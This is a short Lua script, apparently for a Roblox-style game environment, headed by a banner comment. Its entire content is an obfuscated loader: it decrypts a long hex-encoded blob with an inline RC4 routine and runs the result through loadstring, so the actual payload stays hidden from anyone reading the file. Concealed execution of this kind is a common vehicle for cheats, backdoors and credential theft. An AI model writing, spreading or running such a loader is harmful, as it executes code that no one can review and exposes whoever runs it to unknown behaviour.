--[[ ⚓ El Capitan on top ]]
local k="16af306b05274fba00d0ed2e835b8184e3f3210d972b91763f52c545a7bae376"
local d="25617f16c8094dffe1ef3adf8b6bf73b096357fab785ed2444b3c924af2314a724eb7ff4e9e95936c3d755803e2466b612c085d8ff5937366c0c8b01cd74037948754247f172c30589959865a8348ae3a4ab47fa5ef4d471c5e33880777d034bea91045ed250b548b1ae78a0cfbff33178d12ab0ac66ab95997a6d37c889f30a5a32b74dcff792fcc296d79933e3420a0b3918624b52c43915bad7fd795a5a095ce27bfcf3ae985e42b067e9f6d9779d6ad61e6093c860790a2369d9be3d36fea7957abafa47d0f02360d2816efe20ff88bd2aab3666d5c716da9996723209c8b48d707260d56e7b0b22a5681e588760e1c95d186a86cec47ff75c45fdead48f44f0181291f67c3fdc0f9ee2c429e45fd4eea9a000fe8413ae7a6adc80b10d82807cfa7733530ce97605f2076218dd60136dc013308d0b23dab7859deb538936fe0a2d731ea492ddebd9eea036b724493be8e6277a037efbd1c67212b74c6b209e20e9ec901b02823528b540ffe881049857da8da7bcebfcc42bc71f632ac91e3ef72e2e5a53bc41a69000d09467eaeaa6f51f60a38bf8f5c778e6125fb4e82438ca1d210572a8ff8994b16d4571a4a9993983b9be3729ba64779bc40e14e6d80d863ca3c92f99704319b6d1fd7d9a26dd21b58ab49141763bde09ece11e2ad6927e51d0bbaa977d88239982e053a8ed298d0ae22db7a826ba26c3c7e499903f455bc5814d94f01f9c8f0f7150f9551685ccdc371e659daa80ea7cf0f221ac9cfc27788aa9a46a94bddd0d1dd4f0daf960cd11879f479aec47e5b7c0996b576a2b88871f82b9537782d5b90bc50fd1813e7842b9deb48164add4be24a52133b33504713007053f5936c1ed13a8ede1863febdeae1c933e36def91ca73bf09119f782d527fe1df6ac32bdd317ccdc42c7ed20c3ce6b25587f35ae665bb30e2676cf4f44674e645388"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
